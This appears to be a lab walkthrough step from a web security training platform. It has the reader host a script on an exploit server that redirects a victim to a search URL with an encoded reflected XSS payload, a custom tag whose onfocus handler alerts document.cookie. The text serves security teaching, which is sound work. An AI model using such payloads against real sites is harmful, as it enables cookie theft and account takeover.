1. Go to the exploit server and paste the following code, replacing `YOUR-LAB-ID` with your lab ID:
    
    `<script> location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x'; </script>`
2. Click "Store" and "Deliver exploit to victim".